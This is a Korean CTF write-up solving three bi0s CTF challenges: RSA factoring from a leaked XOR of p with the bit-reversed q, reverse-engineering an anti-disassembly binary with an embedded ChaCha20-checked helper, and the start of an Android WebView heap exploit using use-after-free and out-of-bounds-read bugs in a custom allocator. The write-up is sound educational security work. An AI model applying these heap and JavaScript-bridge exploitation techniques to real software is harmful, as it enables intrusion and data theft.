# crypto/Veiled XOR

### Challenge

chall.py:

```python
from Crypto.Util.number 
import getPrime, bytes_to_long

n = (p := getPrime(1024)) * (q := getPrime(1024))

print(f"n : {n}\nc : {pow(bytes_to_long(flag), 65537, n)}\nVeil XOR: {p ^ int(bin(q)[2:][::-1], 2)}")
```

`n` 과 `c` 외에 `p ^ rev(q)` 가 함께 주어진다. `rev(q)` 는 `q` 의 비트열을 뒤집은 값이다.

`p` 와 `q` 가 모두 1024비트이고 소수라 최상위 비트와 최하위 비트가 둘 다 1이므로, 두 값의 비트열 길이가 정확히 1024로 맞는다. 따라서 rev 함수는 인덱스를 그대로 inverse시킨다.

즉, p ^ req(q) 값을 이용해 p, q를 복원하는 문제이다. 

$$
\mathrm{veil}[i] = p[i] \oplus q[1023 - i]
$$

이때 덱스는 최상위 비트 기준이다. 즉 유출된 비트 하나가 `p` 의 상위 비트와 `q` 의 하위 비트를 묶는다. 바꿔 말하면 `p` 를 위에서부터, `q` 를 아래에서부터 동시에 세워 나갈 수 있다.

이를 이용해 DFS로 비트를 한 단계씩 확장한다. 

처음에는 소수의 성질로 인해 `p` 와 `q` 의 최상위 비트와 최하위 비트가 모두 1임을 알고 시작한다. 이후 각 단계에서는 `veil[l]` 과 `veil[1023-l]` 두 비트를 사용하여 `p` 의 상/하위 비트와 `q` 의 상/하위 비트를 하나씩 추가한다.

각 XOR 식은 가능한 경우가 두 가지뿐이므로, 한 단계에서 가능한 조합은 총 네 가지이다. 코드의 `BRANCHES` 테이블은 이 네 가지 분기를 미리 정리한 것이다.

$l$ 단계까지 진행하면 `p` 의 상위 $l$ 비트와 하위 $l$ 비트, `q` 의 상위 $l$ 비트와 하위 $l$ 비트가 결정된 상태가 된다. 단순히 탐색하면 경우의 수가 $4^{512}$ 에 달하므로, 매 단계마다 다음 두 가지 조건으로 가지치기를 수행한다.

첫째, 아직 모르는 가운데 비트를 전부 0 또는 1로 채워 만들 수 있는 max, min 값을 계산하면 반드시 다음을 만족해야한다. 

$$
p_{\min} \cdot q_{\min} \le n \le p_{\max} \cdot q_{\max}
$$

이 범위를 벗어나면 해당 분기는 더 이상 정답이 될 수 없으므로 제거한다. 

둘째, 곱셈의 하위 비트는 하위 비트들만으로 결정되므로 다음이 항상 성립해야 한다.

$$
p_{\mathrm{low}} \cdot q_{\mathrm{low}} \equiv n \pmod{2^{l-1}}
$$

즉 현재까지 복원한 하위 비트만으로도 `n` 의 하위 비트와 일치해야 하며, 그렇지 않은 분기 역시 제거한다.

$l=512$ 에 도달하면 위에서 내려온 비트와 아래에서 올라온 비트가 만나 `p` 전체가 완성된다. 

마지막으로 `p` 가 실제 약수인지 `N % p == 0` 만 확인하면 `q = N/p` 를 얻을 수 있고, 이후 RSA 복호화를 하면된다. 

### Solve

```python
import sys
from Crypto.Util.number import inverse, long_to_bytes

sys.setrecursionlimit(5000)

BITS = 1024
HALF = BITS // 2
E = 65537

N = 25650993834245004720946189793874326497984795849338302417110946799293291648040249066481025511053012034073848003478136002015789778483853455736405270138192685004206122168607287667373629714589814547144217162436740164024414206705483947822707673759856022882063396271521077034396144039740088690783163935477234001508676877728359035563304374705319120303835098697559771353065115371216095633826663393222290375210498159025443467666369652776698531368926392564476840557482790175694984871271075976052162527476586777386578254654222259777299785563550342986250558793337690540798983389913689337683350216697595855274995968459458553148267
C = 7874419222145223100478995004906732383469089972173454594282476506666095078687712494332749473566534625352139353593310707008146533254390514332880136585545606758108380402050369451711762195058199249765633645224407166178729834108159734540770902813439688437621416030538050164358987313607945402928893945400086827254622507315341530235984071126104731692679123171962413857123065243252313290356908958113679070546907527095194888688858140118665219670816655147095649132221436351529029926610142793850463533766705147562234382644751744682744799743855986811769162311342911946128543115444104102909314075691320520722623778914052878038508
VEIL = 26845073698882094013214557201710791833291706601384082712658811014034994099681783926930272036664572532136049856667171349310624166258134687815795133386046337514685147643316723034719743474088423205525505355817639924602251866472741277968741560579392242642848932606998045419509860412262320853772858267058490738386

veil_bits = bin(VEIL)[2:].zfill(BITS)

# veil[l]     -> p 상위 비트와 q 하위 비트
# veil[-1-l]  -> p 하위 비트와 q 상위 비트
BRANCHES = {
    ("1", "1"): (("1", "0", "1", "0"), ("0", "0", "1", "1"), ("1", "1", "0", "0"), ("0", "1", "0", "1")),
    ("1", "0"): (("1", "0", "0", "0"), ("0", "0", "0", "1"), ("1", "1", "1", "0"), ("0", "1", "1", "1")),
    ("0", "1"): (("0", "0", "1", "0"), ("0", "1", "0", "0"), ("1", "0", "1", "1"), ("1", "1", "0", "1")),
    ("0", "0"): (("0", "0", "0", "0"), ("1", "0", "0", "1"), ("0", "1", "1", "0"), ("1", "1", "1", "1")),
}

found = []


def search(p_high, q_high, p_low, q_low):
    if found:
        return

    level = len(p_high)
    middle = BITS - 2 * level

    p_min = int(p_high + "0" * middle + p_low, 2)
    p_max = int(p_high + "1" * middle + p_low, 2)
    q_min = int(q_high + "0" * middle + q_low, 2)
    q_max = int(q_high + "1" * middle + q_low, 2)

    if p_min * q_min > N or p_max * q_max < N:
        return
    if int(p_low, 2) * int(q_low, 2) % (2 ** (level - 1)) != N % (2 ** (level - 1)):
        return

    if level == HALF:
        if N % p_min == 0:
            found.append(p_min)
        return

    key = (veil_bits[level], veil_bits[BITS - 1 - level])
    for ph, qh, pl, ql in BRANCHES[key]:
        search(p_high + ph, q_high + qh, pl + p_low, ql + q_low)


search("1", "1", "1", "1")

p = found[0]
q = N // p
d = inverse(E, (p - 1) * (q - 1))

print(long_to_bytes(pow(C, d, N)).decode())
```

### Reference

- https://ljahum.github.io/articles/rsaallintwo/#pqp--inv_q

---

# rev/Onam Sadya

### Challenge

Challenge IDA에서 바이너리를 열면 어셈블리가 다 깨진 걸 볼 수 있는데, `.text` 전반에 다음 패턴이 반복적으로 들어있기 때문이다 

```
asm
0F 85 07 00 00 00    jne next
0F 84 01 00 00 00    je  next
E9                   ; junk byte
next:
```
 ![](images/bi0s_CTF_2025_1.png) 
실제로는 ZF가 0이면 `jne`, 1이면 `je`가 실행되므로 실행 흐름은 항상 `next`로 이동한다. 따라서 두 분기 사이의 `0xE9`에는 도달할 수 없다.

하지만 디스어셈블러는 이 바이트를 `jmp rel32`의 opcode로 해석하고, 뒤의 실제 명령어 4바이트까지 offset으로 소비한다. 그 결과 이후 control flow가 같이 깨진다.

이 경우 실행되지 않는 `0xE9`를 `NOP`으로 치환하면 된다. 

```python
from pathlib import Path

SEARCH_PATTERN = b"\x0F\x85\x07\x00\x00\x00\x0F\x84\x01\x00\x00\x00"
data = bytearray(Path("ഓണസദ്യ").read_bytes())

offset = 0
count = 0
while (index := data.find(SEARCH_PATTERN, offset)) != -1:
    target = index + len(SEARCH_PATTERN)
    assert data[target] == 0xE9
    data[target] = 0x90
    count += 1
    offset = target + 1

Path("deob_onam").write_bytes(data)
print(count)  # 155
```

앞의 `jne`와 `je`가 동일한 주소로 분기하는 패턴의 0xE9만 찾아 수정한다. 

이렇게 패치한 파일에서는 `main`, `SIGILL` 핸들러 , username 검증 함수까지 정상적으로 복원된다.

 `main` 로직을 가독성 좋게 표현하면 다음과 같다. 

```c
int main(void)
{
    char *username = read_line("Username: ");
    char *password = read_line("Password: ");
    size_t len = strlen(username);

    srand(1234);

    uint8_t *random_bytes = mmap(
        NULL,
        len,
        PROT_READ | PROT_WRITE,
        MAP_SHARED | MAP_ANONYMOUS,
        -1,
        0
    );

    if (fork() == 0) {
        for (int i = 0; i < len; i++)
            random_bytes[i] = rand();

        exit(0);
    }

    wait(NULL);

    install_sigill_handler(sigill_handler);

    asm("ud2");
    asm(".byte 1");

    uint8_t *counts =
        build_counts(username, random_bytes, 12);

    if (verify_username(counts, username) == 1)
        print_success();
    else
        print_failure();
}
```

`srand(1234)`는 `fork()` 전에 호출되므로 자식 프로세스는 초기화된 PRNG 상태를 그대로 상속한다. 
자식이 생성한 값은 `MAP_SHARED` 영역에 기록되므로 `wait()` 이후 부모에서도 읽을 수 있다. 또한 `rand()`의 반환값을 `uint8_t`에 저장하므로 실제 검증에는 각 결과의 하위 8비트만 사용된다.

다음으로, marker가 붙은 UD2를 봐야한다. 이 바이너리에는 `UD2`를 두 군데에서 찾아볼 수 있다. 

```asm 
// main 
asm("ud2"); 
asm(".byte 1"); 

// verify_username 
asm("ud2"); 
asm(".byte 2");
```

`SIGILL` handler는 fault가 발생한 RIP를 `ucontext`에서 가져오고, `RIP+2`의 marker에 따라 동작을 선택한다.

```c
static void sigill_handler(
    int sig,
    siginfo_t *si,
    ucontext_t *ctx)
{
    uint8_t *rip =
        (uint8_t *)ctx->uc_mcontext.gregs[REG_RIP];

    if (rip[2] == 1) {
        mismatch_count = 0;
    }
    else if (rip[2] == 2) {
        write_file(
            "./payasam",
            embedded_elf,
            0xcc610
        );

        char *argv[] = {
            "payasam",
            decimal_pid,
            password,
            username + 12,
            NULL
        };

        if (fork() == 0)
            execv("./payasam", argv);

        wait(NULL);
        unlink("./payasam");
    }

    ctx->uc_mcontext.gregs[REG_RIP] += 3;
}
```

이때 `UD2 01`은 전역 검증 state 같은 걸 초기화하고, `UD2 02`는 바이너리 내부에 임베딩된 ELF를 `payasam`으로 저장해 실행한다. 마지막에 RIP를 3바이트 증가시키므로 `UD2`와 marker를 모두 건너뛰고 원래 코드로 복귀한다. 여기서 `UD2`는 단순한 exception 용 명령이 아니라, marker를 opcode처럼 사용하는 dispatcher처럼 동작한다.

### Username prefix

`main`은 `srand(1234)`를 호출한 뒤 자식 프로세스에서 username 길이만큼 `rand()`를 실행한다. seed가 고정되어 있으므로 glibc 환경에서 처음 12바이트는 항상 다음 값이다.

```text
0e 83 0b 73 ec f5 4b 4a 74 35 e7 f1
```

username 앞 12바이트는 `0x4180` 함수에서 검증에 사용할 배열로 변환된다. 먼저 username과 random byte를 각각 MSB-first bit array로 바꾼다.

```c
uint8_t *byte_to_bits(uint8_t value)
{
    uint8_t *bits = malloc(8);

    for (int i = 0; i < 8; i++)
        bits[i] = (value >> (7 - i)) & 1;

    return bits;
}
```

이후 username의 `j`번째 bit와 random byte의 `j`번째 이후 bit를 비교하고, 같은 값의 개수를 센다.

```c
uint8_t *build_counts(
    const uint8_t *username,
    const uint8_t *random_bytes,
    size_t length)
{
    uint8_t *result = calloc(length * 8, 1);

    for (int i = 0; i < length; i++) {
        uint8_t *u = byte_to_bits(username[i]);
        uint8_t *r = byte_to_bits(random_bytes[i]);

        for (int j = 0; j < 8; j++) {
            for (int k = j; k < 8; k++)
                result[i * 8 + j] += u[j] == r[k];
        }
    }

    return result;
}
```

즉 각 원소는 다음과 같다.

```python
count[i][j] = sum(
    user_bits[i][j] == random_bits[i][k]
    for k in range(j, 8)
)
```

username의 한 바이트는 같은 위치의 random byte에만 영향을 받으므로, 12바이트 전체를 한 번에 탐색할 필요는 없다. 각 위치마다 256개 값을 대입해 count 조건을 만족하는 후보만 남기면 된다.

`verify_username`은 이 검증을 여러 state로 나눈 dispatcher 형태다. 각 state에서 다음 state로 이동하는 조건만 정리하면 원래 로직은 다음과 같다.

```c
int verify_username(const uint8_t counts[96], const char *username)
{
    mismatch_count = 0;

    for (int i = 0; i < 12; i++) {
        char actual[9];
        char expected[9];

        for (int j = 0; j < 8; j++) {
            actual[j] = counts[i * 8 + j] + '0';
            expected[j] = TARGET_COUNTS[i * 8 + j] + '0';
        }

        actual[8] = 0;
        expected[8] = 0;

        if (compare_8(actual, expected) != 0)
            mismatch_count++;
    }

    uint8_t digest[32];
    sha256(username, 12, digest);

    if (mismatch_count != 0 ||
        memcmp(digest, TARGET_HASH, 32) != 0)
        return -1;

    asm("ud2");
    asm(".byte 2");

    return 1;
}
```

각 바이트별 후보를 구하고, 마지막에 SHA-256을 적용하면 된다.

```python
import hashlib
import itertools

TARGET_COUNTS = [
    5,3,3,3,1,1,1,0, 5,2,2,3,2,1,0,0,
    5,3,3,3,1,1,2,0, 3,5,4,2,2,2,0,0,
    3,4,3,3,2,2,0,0, 2,5,2,2,2,1,1,1,
    4,4,3,2,3,1,0,0, 5,3,2,3,2,1,1,0,
    4,4,3,3,3,1,2,0, 4,4,4,3,2,2,1,0,
    2,5,4,3,3,0,2,0, 3,4,3,2,3,1,1,1,
]

random_bytes = bytes.fromhex(
    "0e830b73ecf54b4a7435e7f1"
)

target_hash = bytes.fromhex(
    "92296a48f0fdef241708bf2aa7e62e38"
    "420d8c0147ed6b18de9e8accd890507d"
)

def bits(value):
    return [
        (value >> shift) & 1
        for shift in range(7, -1, -1)
    ]

def encode_byte(candidate, reference):
    u = bits(candidate)
    r = bits(reference)

    return [
        sum(u[j] == r[k] for k in range(j, 8))
        for j in range(8)
    ]

candidates = []

for i, reference in enumerate(random_bytes):
    expected = TARGET_COUNTS[i * 8:(i + 1) * 8]

    candidates.append([
        value
        for value in range(256)
        if encode_byte(value, reference) == expected
    ])

for value in itertools.product(*candidates):
    value = bytes(value)

    if hashlib.sha256(value).digest() == target_hash:
        print(value)
        break
```

```text
prefix = ShrlkCheetzu
```

### embeded ELF와 password

Username prefix 검사를 통과하면 `UD2 02`가 실행된다. `SIGILL` handler는 메인 바이너리 내부의 ELF를 `payasam`으로 저장하고 다음 인자로 실행한다.

```text
argv[1] = parent PID
argv[2] = password
argv[3] = username[12:]
```

helper는 먼저  안티디버깅 목적으로`/proc/<pid>/status`에서 `TracerPid`를 읽어 부모 프로세스에 debugger가 붙어 있는지 검사한다. 

이후 난독화 목적으로 password 검증에 사용하는 함수들을 호출 직전에 복호화하고, 실행이 끝나면 다시 암호화한다.

```c
decrypt(region);
call_region();
decrypt(region);
```

복호화 함수는 다음 반복 XOR을 수행한다.

```python
KEY = b"iy4#V#V5dEV4Ws##"

for i in range(size):
    function[i] ^= KEY[i % len(KEY)]
```

XOR은 같은 연산을 두 번 적용하면 원래 값으로 돌아오므로, 같은 함수가 암복호화에 모두 사용된다.

```text
cipher ^ key = plain
plain  ^ key = cipher
```

메인 바이너리의 `0xb000`부터 `0xcc610`바이트를 추출하면 helper ELF를 얻을 수 있다. 

```python
from pathlib import Path

main = Path("deob_onam").read_bytes()
helper = bytearray(
    main[0xB000:0xB000 + 0xCC610]
)

key = b"iy4#V#V5dEV4Ws##"

regions = [
    (0x402D4B, 0x113),
    (0x402E5E, 0x1AD),
    (0x4023BE, 0x098),
    (0x402663, 0x233),
    (0x402896, 0x020),
    (0x4028B6, 0x495),
    (0x40235E, 0x060),
    (0x401A10, 0x14D),
]

for address, size in regions:
    offset = address - 0x400000

    for i in range(size):
        helper[offset + i] ^= key[i % len(key)]

Path("helper_deob").write_bytes(helper)
```

이 helper는 코드 영역이 virtual address `0x400000`을 기준으로 배치되어 있으므로 `address - 0x400000`으로 파일 내 offset을 계산할 수 있다. 

복호화한 helper를 분석하면 password는 ChaCha20으로 암호화된 뒤 17바이트 상수와 비교된다.

ChaCha state의 첫 4개 word는 각각 `0xdeadbeef`와 XOR되어 있다.

```c
state[0] = 0xbfddc68a ^ 0xdeadbeef;
state[1] = 0xed8dda81 ^ 0xdeadbeef;
state[2] = 0xa7cf93dd ^ 0xdeadbeef;
state[3] = 0xb58ddb9b ^ 0xdeadbeef;
```

이를 복원하면 다음 값이 나온다.

```text
61707865 3320646e 79622d32 6b206574
```

문자열로 해석하면 ChaCha20의 `"expand 32-byte k"` 상수이다. 여기에 16-word state 구조와 quarter round의 rotate 상수값 `16, 12, 8, 7`을 확인할 수 있으므로 표준 ChaCha20 구현임을 알 수 있다.

사용되는 값은 다음과 같다.

```text
key        = 2c9b5f03f2c324d1df65ec540dd2429e
             9256bb5fe918f0bf2815d77a47580677
nonce      = 4061f213253338dc024e2789
counter    = 0
ciphertext = 3e02682025a97ef0db4a85b51dbf1b79c2
```

ChaCha20은 plaintext와 keystream을 XOR해 암호화하므로, ciphertext에 같은 keystream을 XOR하면 원문을 얻을 수 있다.

```text
password = l4d1eS-m4n-2i6-fr
```

### Username suffix

Password가 맞으면 helper는 `username[12:]`의 14바이트를 VM memory에 저장한다.

```c
for (int i = 0; i < 14; i++)
    memory[0x1243 + i] = username_suffix[i];

for (int i = 0; i < 14; i++) {
    memory[0x3000 + i] = A[i];
    memory[0x4000 + i] = B[i];
    memory[0x3500 + i] = C[i];
}
```

VM은 `(opcode, operand1, operand2)` 형태의 명령을 읽고, load, store, add, sub, mul, xor, jump 연산을 VM memory 위에서 실행한다.

전체 opcode는 28개지만, 실제 bytecode에서 사용되는 연산과 데이터 흐름만 정리하면 검증식은 다음과 같이 단순화된다. 

```c
uint32_t result = 0;

for (int i = 0; i < 14; i++) {
    uint32_t value =
        A[i] ^ (
            C[i] *
            (username_suffix[i] + B[i])
        );

    result += value;
}

if (result == 0)
    puts("PASSED DAT SHI");
```

사용되는 배열은 다음과 같다.

```python
A = [
    1048, 616, 714, 872, 630, 94, 455,
    402, 1152, 560, 408, 798, 603, 1190
]

B = [
    23, 28, 12, 8, 11, 10, 13,
    26, 20, 25, 25, 24, 16, 9
]

C = [
    8, 8, 6, 8, 5, 1, 7,
    3, 9, 5, 3, 6, 9, 10
]
```

각 XOR 결과는 작은 unsigned 값이고, 14개 항의 최대 합도 `2^32`보다 작으므로 overflow는 발생하지 않는다. 따라서 최종 합이 0이 되려면 각 항이 모두 0이어야 한다.

```text
A[i] ^ (C[i] * (suffix[i] + B[i])) = 0
```

즉 다음 식이 성립한다.

```text
A[i] = C[i] * (suffix[i] + B[i])
```

따라서 각 문자는 독립적으로 역산할 수 있다.

```python
suffix = bytes(
    a // c - b
    for a, b, c in zip(A, B, C)
)

print(suffix)
```

```text
suffix = l1kesT4llWom3n
```

최종 입력은 다음과 같다.

```text
username = ShrlkCheetzul1kesT4llWom3n
password = l4d1eS-m4n-2i6-fr
```

추출한 helper를 직접 실행해 password와 suffix 검사를 확인할 수 있다.

```text
$ ./helper_deob 999999 l4d1eS-m4n-2i6-fr l1kesT4llWom3n
Password verified.

PASSED DAT SHI
```

### Reference 
- https://grazfather.github.io/posts/2016-09-18-anti-disassembly/
- https://blog.naver.com/potatoisveryummy/223893083270

---

# pwn/CrateCrack

### Challenge

```
.
├── Dockerfile
├── app.apk
├── flag
├── readme.md
└── script.py
```

`script.py`는 Android 11 x86_64 에뮬레이터에 APK와 플래그를 넣고, 참가자가 제출한 URL을 `MainActivity`에 전달하는 스크립트로 실제 원격 서버의 실행 구조를 보여준다. 

`MainActivity` 클래스는 `libsupernova.so`와 `libbob.so`를 로드하고 native 메서드와 Javascript Interface를 정의한다. 

```java
static {
    System.loadLibrary("supernova");
    System.loadLibrary("bob");
}

public native void whiplash(MainActivity activity);
public native long addNote(byte[] data);
public native void deleteNote(long idx);
public native void edit(byte[] data, long idx);
public native String getContent(long idx);
public native String getId(long idx);
public native void encryption();

@JavascriptInterface
public long secure_addNote(byte[] data);

@JavascriptInterface
public void secure_deleteNote(long idx);

@JavascriptInterface
public void secure_edit(byte[] data, long idx);

@JavascriptInterface
public String secure_getContent(long idx);

@JavascriptInterface
public String secure_getId(long idx);

@JavascriptInterface
public void secure_encryption();

protected void onCreate(Bundle state) {
    super.onCreate(state);
    whiplash(this);
}
```

`onCreate()`는 native 함수인 `whiplash()`를 호출한다. 따라서 먼저 `libsupernova.so`에서 export된 `Java_bi0sctf_challenge_MainActivity_whiplash`를 확인했다.

`whiplash()`는 Intent로 전달받은 URL을 WebView에서 열고, 현재 `MainActivity` 객체를 `aespa`라는 이름의 JavaScript Interface로 등록한다.

```java
String url = getIntent().getStringExtra("url");

webView.getSettings().setJavaScriptEnabled(true);
webView.getSettings().setCacheMode(WebSettings.LOAD_NO_CACHE);
webView.addJavascriptInterface(this, "aespa");
webView.setWebViewClient(new WebViewClient());
webView.setWebChromeClient(new WebChromeClient());
webView.loadUrl(url);
```

따라서 제출할 URL에 다음과 같은 JavaScript를 올려 두면 WebView에서 native method를 호출할 수 있다.

```javascript
aespa.secure_addNote([0x41, 0]);
```

나머지 native method는 모두 `libbob.so`에 같은 JNI 이름으로 export되어 있다.

```text
addNote()    -> Java_bi0sctf_challenge_MainActivity_addNote
deleteNote() -> Java_bi0sctf_challenge_MainActivity_deleteNote
edit()       -> Java_bi0sctf_challenge_MainActivity_edit
getContent() -> Java_bi0sctf_challenge_MainActivity_getContent
getId()      -> Java_bi0sctf_challenge_MainActivity_getId
encryption() -> Java_bi0sctf_challenge_MainActivity_encryption
```

각 함수의 동작은 다음과 같다.

```c
void *noteBook[10];
uint64_t noteCount;

jlong addNote(JNIEnv *env, jobject self, jbyteArray data) {
    if (noteCount == 10)
        return -1;

    char *s = (*env)->GetByteArrayElements(env, data, NULL);
    if (strlen(s) >= 0x20)
        return -1;

    noteBook[noteCount] = talloc(strlen(s), s);
    return noteCount++;
}

void deleteNote(JNIEnv *env, jobject self, jlong idx) {
    if (idx < 10) {
        tree(noteBook[idx]);
        noteCount--;
    }
}

void edit(JNIEnv *env, jobject self, jbyteArray data, jlong idx) {
    if (idx >= 10)
        return;

    char *s = (char *)(*env)->GetByteArrayElements(env, data, NULL);
    size_t len = strlen(s);

    if (len >= 0x20)
        return;

    memcpy(noteBook[idx], s, len);
    noteBook[idx][len] = '\0';
}

jstring getContent(JNIEnv *env, jobject self, jlong idx) {
    return (*env)->NewStringUTF(
        env, idx < 10 ? "Only for premium users." : "lol nice try."
    );
}

jstring getId(JNIEnv *env, jobject self, jlong idx) {
    if (idx >= 10)
        return "Nice Try";

    uint64_t value = *(uint64_t *)((char *)noteBook[idx] + 0x20);
    return toJavaDecimalString(env, value);
}

void encryption(JNIEnv *env, jobject self) {
    trigger_encryption();
}
```

`encryption()` 함수가 호출하는 `trigger_encryption()`의 동작을 단순화하면 다음과 같다.

```c
void trigger_encryption(void) {
    static const uint8_t message1[] =
        "Lord, grant me the strength to accept the things I cannot change; "
        "Courage to change the things I can; And wisdom to know the difference.";

    static const uint8_t message2[] =
        "Wherever There Is Light, There Are Always Shadows";

    uint8_t private_key[32];
    uint8_t hash1[32];
    uint8_t hash2[32];
    uint8_t signature1[64];
    uint8_t signature2[64];
    uint8_t plaintext[32];
    uint8_t ciphertext[64] = {0};
    uint8_t digest[32];
    uint8_t aes_key[16];
    uint8_t iv[16];

    fread(private_key, 1, 0x20, urandom);

    SHA256(message1, 136, hash1);
    SHA256(message2, 49, hash2);

    secp256k1_ecdsa_sign(
        context,
        signature1,
        hash1,
        private_key,
        nonce_callback,
        NULL
    );

    secp256k1_ecdsa_sign(
        context,
        signature2,
        hash2,
        private_key,
        nonce_callback,
        NULL
    );

    memcpy(plaintext, "CTF{sample_flag_here}", 21);
    memset(plaintext + 21, 0x0b, 11);

    memcpy(iv, private_key, 0x10);

    SHA256(private_key, 0x20, digest);
    memcpy(aes_key, digest, 0x10);

    AES_128_CBC_encrypt(
        plaintext,
        ciphertext,
        aes_key,
        iv
    );

    talloc(0x40, signature1);
    talloc(0x40, signature2);
    talloc(0x20, ciphertext);
    talloc(0x41, public_key);
}
```

함수는 `/dev/urandom`에서 랜덤한 32바이트 ECDSA 개인키를 생성한 뒤, 두 개의 하드코딩된 메시지의 SHA-256 hash를 계산한다.

이후 `libsecp256k1`의 기본 nonce 생성 함수 대신 직접 구현한 `nonce_callback`함수를 사용해, 같은 개인키로 두 메시지에 각각 ECDSA 서명을 생성한다.

이어 개인키의 앞 16바이트를 IV로 사용하고, 개인키의 SHA-256 hash 앞 16바이트를 AES key로 사용해 플래그를 AES-128-CBC로 암호화한다.

마지막으로 두 서명과 플래그 암호문, 공개키를 같은 `talloc` heap에 저장한다.

```
request 0x40 : signature 1
request 0x40 : signature 2
request 0x20 : flag ciphertext
request 0x41 : public key
```

따라서 목표는 note API의 취약점을 이용해 두 서명과 암호문을 leak한 뒤, 취약한 nonce 생성 방식으로부터 ECDSA 개인키를 복구하고 암호문을 복호화하는 것이다.

이때`talloc()`과 `tree()`함수를 통해 note의 메모리가 관리되므로, allocator를 먼저 분석해보자! 
### Custom Allocator

`talloc()`은 처음 호출될 때 `0x1000`바이트의 heap을 `mmap()`으로 할당한다. 

그리고 `tree()`는 해제된 chunk를 chunk 크기가 `0x100` 이하이면 short bin, 그보다 크면 long bin의 이중 연결 리스트로 관리한다.

chunk의 구조는 다음과 같다.

```
ptr - 0x08 : chunk_size | in_use
ptr + 0x00 : payload / FWD
ptr + 0x08 : payload / BKD
```

`ptr`은 사용자에게 반환되는 payload 주소다. chunk가 해제되면 payload의 첫 두 qword가 각각 free-list의 `FWD`와 `BKD`로 사용된다.

`talloc()`은 요청 크기가 8바이트 이하이면 payload 크기를 최소 `0x10`바이트로 올린다. 이후 8바이트 header를 더하고 전체 크기를 `0x10` 단위로 정렬한다.

```c
size_t payload_size = size <= 8 ? 0x10 : size;
size_t chunk_size = ALIGN(payload_size + 8, 0x10);
```

따라서 요청 크기가 `0x18` 이하이면 실제 chunk 크기는 모두 `0x20`이 된다.

```
size <= 0x18
    → payload_size + 8 <= 0x20
    → ALIGN(..., 0x10) = 0x20
```

`talloc()`은 bin을 최대 20개까지 순회해 best-fit chunk를 찾는다. 적당한 free chunk가 없으면 top chunk를 전진시켜 새로운 chunk를 할당한다.

전체 동작을 단순화하면 다음과 같다.

```c
void *talloc(size_t size, const void *src) {
    init_heap_if_needed();

    size_t copy_size = size <= 8 ? 0x10 : size;
    size_t chunk_size = ALIGN(copy_size + 8, 0x10);

    void *ptr = find_best_fit(chunk_size);

    if (ptr != NULL)
        unlink(ptr);
    else
        ptr = take_from_top(chunk_size);

    memcpy(ptr, src, copy_size);

    if (IN_USE(ptr))
        terror("Overwriting Chunks !!");

    SET_IN_USE(ptr);
    return ptr;
}
```

`talloc()`은 free-list에서 선택한 chunk를 꺼내면서 `FWD`와 `BKD`를 따라 연결 리스트를 갱신한다. 

```
FWD(ptr)->BKD = BKD(ptr);
BKD(ptr)->FWD = FWD(ptr);
```

`tree()`는 chunk를 해제하고 free-list에 추가하는, 일반적인 `free()` 역할을 하는 함수다.

먼저 chunk의 in_use 비트를 지운다. 이후 해제한 chunk가 top chunk와 바로 인접해 있으면 두 영역을 병합하여 top chunk를 확장한다.

그 외의 chunk는 크기가 `0x100` 이하이면 short bin, 그보다 크면 long bin의 맨 앞에 삽입한다.

```c
void tree(void *ptr) {
    if (!IN_USE(ptr))
        terror("Double Tree !!");

    size_t size = CHUNK_SIZE(ptr);
    CLEAR_IN_USE(ptr);

    if (ptr + size - 8 == top_chunk) {
        rewind_top(size);
        return;
    }

    void **head =
        size <= 0x100 ? &HEAD_SHORT : &HEAD_LONG;

    FWD(ptr) = *head;
    BKD(ptr) = head;

    if (*head != NULL)
        BKD(*head) = ptr;

    *head = ptr;
}
```

### Vulnerabilities

JNI 함수에는 OOB read와 UAF 취약점이 있어서, 이를 조합하면 allocator의 free-list를 조작할 수 있다.

#### OOB read

`addNote()`는 입력 문자열의 길이인 `strlen(s)`를 그대로 `talloc()`에 전달한다.

```c
char *s = (*env)->GetByteArrayElements(env, data, NULL);

if (strlen(s) >= 0x20)
    return -1;

noteBook[noteCount] = talloc(strlen(s), s);
```

앞서 살펴본 크기 계산에 따라 입력 길이가 `0x18` 이하인 note는 `0x20` 크기의 chunk에 저장된다.

반면 `getId()`는 실제 chunk 크기를 확인하지 않고 항상 `noteBook[idx] + 0x20`의 8바이트를 읽는다.

```c
uint64_t value =
    *(uint64_t *)((char *)noteBook[idx] + 0x20);
```

`0x20` 크기의 chunk에서 각 주소의 배치는 다음과 같다.

```
noteBook[idx] - 0x08 : 현재 chunk의 header
noteBook[idx]        : 현재 chunk의 payload
noteBook[idx] + 0x18 : 다음 chunk의 header
noteBook[idx] + 0x20 : 다음 chunk의 payload
```

따라서 짧은 note에 대해 `getId()`를 호출하면 OOB read로 인접한 chunk의 첫 qword를 읽을 수 있다. 인접 chunk가 해제된 상태라면 이 위치에는 free-list의 `FWD` 포인터가 저장되므로, 이를 이용해 heap 주소를 릭하고 heap base를 계산할 수 있다.

#### Use-after-free

`deleteNote()`는 chunk를 해제한 뒤 `noteBook[idx]`를 초기화하지 않는다.

```c
void deleteNote(jlong idx) {
    if (idx < 10) {
        tree(noteBook[idx]);
        noteCount--;
    }
}
```

따라서 삭제한 note의 인덱스를 다시 사용하면 해제된 chunk에 계속 접근할 수 있다.

`edit()` 역시 해당 chunk가 해제되었는지 확인하지 않는다.

```c
void edit(jbyteArray data, jlong idx) {
    char *s = GetByteArrayElements(data);
    memcpy(noteBook[idx], s, strlen(s));
}
```

해제된 chunk의 payload에는 free-list의 `FWD`와 `BKD`가 저장되므로, UAF 상태에서 `edit()`을 호출하면 두 포인터를 덮어쓸 수 있다.

이후 `talloc()`이 해당 chunk를 재사용하면서 `unlink()`를 호출하면, 변조된 포인터를 따라 free-list가 갱신된다. 이를 이용해 fake chunk를 free-list에 연결하고, 이후 할당이 암호화 데이터 근처의 원하는 주소를 반환하도록 만들 수 있다.

### Solve-1(Intended)

앞서 살펴본 것처럼 목표는 note API의 취약점을 이용해 동일한 heap에 저장된 두 서명과 암호문을 leak하는 것이다. 

익스플로잇은 크게 다음 두 단계로 구성된다.

1. free-list에 저장된 포인터를 이용해 heap base를 leak한다 
2. fake chunk를 반복해서 만들어 `getId()`의 읽기 위치를 8바이트씩 이동시키며 필요한 데이터를 순차적으로 leak한다 

### Heap leak

먼저 `0x20` 크기의 작은 chunk 두 개와 guard chunk 하나를 연속으로 할당한다. 작은 chunk를 사용하는 이유는 `getId()`가 읽는 `note+0x20`이 바로 다음 chunk의 payload를 가리키기 때문이다. guard chunk는 두 번째 chunk가 top chunk와 병합되는 것을 막는다.

```
할당 후:
[ a: 0x20 ][ b: 0x20 ][ guard ][ top chunk ]
```

